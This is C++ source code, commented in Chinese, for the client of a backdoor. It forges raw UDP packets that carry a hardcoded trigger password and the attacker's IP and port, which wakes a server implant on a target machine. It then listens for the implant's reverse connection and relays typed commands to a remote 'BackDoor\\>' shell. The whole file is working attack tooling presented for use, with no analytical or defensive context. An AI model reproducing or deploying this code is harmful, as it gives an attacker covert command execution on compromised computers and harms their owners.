#include "Client.h"
///////////////////////////////////////////////
//宏定义部分
//////////////////////////////////////////////
//目标IP和源IP根据自身情况设置，注意不能设置为伪IP(例如127.0.0.1)
#define DESTIP	"192.168.74.137"
#define SRCIP	"192.168.74.1"
//目标端口和源端口可以随意设，发送原始UDP时端口不影响
#define DESTPORT	1715
#define SRCPORT		1517
//反弹端口
#define SOURCEPORT	"1517"
//连接密码
#define PASSWORD	"BackDoor-0xQo"
#define BACKLOG		2



///////////////////////////////////////////////////
//函数声明部分
///////////////////////////////////////////////////
//发送UDP包，启动后门服务端
BOOL SendUdp(void);
//CHECKSUM生成
USHORT CheckSum(USHORT* buf,int size);
//UDP CHECKSUM生成
void UdpCheckSum(IP_HEADER* pIphdr,UDP_HEADER* pUdphdr,char* payload,int payloadlen);
//后门客户端启动入口
BOOL ClientEntry(void);


int main()
{
	HANDLE h;

	//启动后门线程
	h=CreateThread(NULL,0,(LPTHREAD_START_ROUTINE)ClientEntry,NULL,NULL,NULL);
	if(h==NULL)
	{
		return -1;
	}

	//客户端线程
	h=CreateThread(NULL,0,(LPTHREAD_START_ROUTINE)SendUdp,NULL,NULL,NULL);
	if(h==NULL)
	{
		return -1;
	}

	//主线程死循环
	while(TRUE)
	{
		Sleep(10000);
	}
	return 0;
}

/////////////////////////////////////////////////////////////////////////////////////////////
//后门客户端启动入口
/////////////////////////////////////////////////////////////////////////////////////////////
BOOL ClientEntry(void)
{
	WSADATA wsa;
	WSAStartup(MAKEWORD(2,2),&wsa);

	SOCKET sockfd = socket(AF_INET,SOCK_STREAM,IPPROTO_TCP);

	SOCKADDR_IN addr;
	addr.sin_family=AF_INET;
	addr.sin_addr.s_addr=INADDR_ANY;
	addr.sin_port=htons(SRCPORT);

	int ret=0;
	ret=bind(sockfd,(LPSOCKADDR)&addr,sizeof(addr));
	ret=listen(sockfd,BACKLOG);
	
	int size = sizeof(addr);
	SOCKET new_fd=accept(sockfd,(sockaddr*)&addr,&size);
	
	char recvBuf[1024*10]={0};
	char sendBuf[1024]={0};

	while(TRUE)
	{
		while(TRUE)
		{
			memset(recvBuf,0,sizeof(recvBuf));
			ret=recv(new_fd,recvBuf,sizeof(recvBuf),0);
			if(ret==-1)
			{
				cout<<"Socket Disconnect!\n"<<endl;
				return FALSE;
			}
			if(strcmp(recvBuf,"BackDoor\\>")==0)
			{
				cout<<recvBuf;
				break;
			}
			cout<<recvBuf<<endl;
		}
		memset(sendBuf,0,sizeof(sendBuf));
		cin.getline(sendBuf,sizeof(sendBuf),'\n');
		send(new_fd,sendBuf,strlen(sendBuf),0);
	}
}

////////////////////////////////////////////////
//发送UDP包，启动后门服务端
////////////////////////////////////////////////
BOOL SendUdp(void)
{
	WSADATA wsa;
	WSAStartup(MAKEWORD(2,2),&wsa);

	char szMsg[1024]={0};
	memset(szMsg,0,sizeof(szMsg));
	//启发包配置
	strcat(szMsg,PASSWORD);
	szMsg[strlen(szMsg)]='|';
	strcat(szMsg,SRCIP);
	szMsg[strlen(szMsg)]=':';
	strcat(szMsg,SOURCEPORT);

	int nMsgLen=strlen(szMsg);

	SOCKET sRaw = socket(AF_INET,SOCK_RAW,IPPROTO_UDP);

	BOOL bIncl=TRUE;
	//设置发送 IPv4 原始报文时，IP 头由你的程序提供，还是由系统生成。
	//BOOL bIncl = TRUE;   // 自己构造 IP 头
	//BOOL bIncl = FALSE;  // 系统生成 IP 头
	//，`IP_HDRINCL` 控制的是发送时的行为，不是“接收时是否包含 IP 头”
	setsockopt(sRaw,IPPROTO_IP,IP_HDRINCL,(char*)&bIncl,sizeof(bIncl));
	
	char buf[1024]={0};

	IP_HEADER *pIphdr = (IP_HEADER*)buf;
	pIphdr->h_verlen = (4<<4|sizeof(IP_HEADER)/sizeof(ULONG));
	pIphdr->total_len = htons(sizeof(IP_HEADER)+sizeof(UDP_HEADER)+nMsgLen);
	pIphdr->ttl = 128;
	pIphdr->proto = IPPROTO_UDP;
	pIphdr->sourceIp.s_addr = inet_addr(SRCIP);
	pIphdr->destIp.s_addr = inet_addr(DESTIP);
	pIphdr->checksum = CheckSum((USHORT*)pIphdr,sizeof(IP_HEADER));

	UDP_HEADER *pUdphdr = (UDP_HEADER*)&buf[sizeof(IP_HEADER)];
	pUdphdr->sourcePort = htons(SRCPORT);
	pUdphdr->destinationPort = htons(DESTPORT);
	pUdphdr->checksum = 0;
	
	char* pData = &buf[sizeof(IP_HEADER)+sizeof(UDP_HEADER)];
	memcpy(pData,szMsg,nMsgLen);

	UdpCheckSum(pIphdr,pUdphdr,pData,nMsgLen);

	//设置目的地址
	SOCKADDR_IN addr={0};
	addr.sin_family=AF_INET;
	addr.sin_port=htons(DESTPORT);
	addr.sin_addr.S_un.S_addr=inet_addr(DESTIP);

	//发送原始UDP封包
	int ret;
	//默认发送100次..
	for(int i=0;i<100;i++)
	{
		Sleep(1000);
	
		ret=sendto(sRaw,buf,sizeof(IP_HEADER)+sizeof(UDP_HEADER)+nMsgLen,0,(sockaddr*)&addr,sizeof(addr));
		if(ret==SOCKET_ERROR)
		{
			char err[1024]={0};
			sprintf(err,"sendto() Failed：%d\n",WSAGetLastError());
			MessageBoxA(NULL,err,NULL,NULL);
			return FALSE;
		}
	}
	closesocket(sRaw);
	MessageBoxA(NULL,"Send Udp OK!",NULL,NULL);

	return TRUE;
}

//////////////////////////////////////////////////////////////
//生成IP协议首部的checksum校验和
/////////////////////////////////////////////////////////////
USHORT CheckSum(USHORT* buf,int size)
{
	unsigned long cksum = 0;

	//将数据以字为单位累加到CKSUM中
	while(size>1)
	{
		cksum+=*buf++;
		size-=sizeof(USHORT);
	}
	//如果为奇数，将最后一个字节扩展到双字，再累加到cksum中
	if(size)
	{
		cksum+=*(UCHAR*)buf;
	}
	//将cksum的高位和低位相加，取反后得到校验和
	cksum=(cksum>>16)+(cksum&0xffff);
	cksum+=(cksum>>16);
	return (USHORT)(~cksum);		//返回求反的cksum
}

///////////////////////////////////////////////////////////////////////
//UDP校验和生成
//////////////////////////////////////////////////////////////////////
void UdpCheckSum(IP_HEADER* pIphdr,UDP_HEADER* pUdphdr,char* payload,int payloadlen)
{
    // UDP 长度 = UDP 首部(8字节) + 载荷
    USHORT udpLen = (USHORT)(sizeof(UDP_HEADER) + payloadlen);
    pUdphdr->Length   = htons(udpLen);  // 填写 UDP Length 字段
    pUdphdr->checksum = 0;              // 计算前置零
    // -------------------------------------------------------
    // 构造 UDP 伪首部（RFC 768）
    //   源IP(4) + 目的IP(4) + 零填充(1) + 协议号(1) + UDP长度(2)
    // -------------------------------------------------------
#pragma pack(push, 1)
    struct UDP_PSEUDO_HEADER
    {
        ULONG  srcIp;
        ULONG  dstIp;
        UCHAR  zero;
        UCHAR  proto;
        USHORT udpLen;
    } pseudo;
#pragma pack(pop)
    pseudo.srcIp  = pIphdr->sourceIp.s_addr;
    pseudo.dstIp  = pIphdr->destIp.s_addr;
    pseudo.zero   = 0;
    pseudo.proto  = IPPROTO_UDP;        // 17
    pseudo.udpLen = htons(udpLen);
    // -------------------------------------------------------
    // 把 伪首部 + UDP首部 + 载荷 拼成连续缓冲后计算校验和
    // -------------------------------------------------------
    int totalLen = (int)(sizeof(pseudo) + sizeof(UDP_HEADER) + payloadlen);
    // 末尾多分配 1 字节并清零，应对奇数长度时的补齐
    char* buf = (char*)calloc(totalLen + 1, 1);
    if (!buf) return;
    char* p = buf;
    memcpy(p, &pseudo,  sizeof(pseudo));     p += sizeof(pseudo);
    memcpy(p, pUdphdr,  sizeof(UDP_HEADER)); p += sizeof(UDP_HEADER);
    memcpy(p, payload,  payloadlen);
    pUdphdr->checksum = CheckSum((USHORT*)buf, totalLen);
    free(buf);
}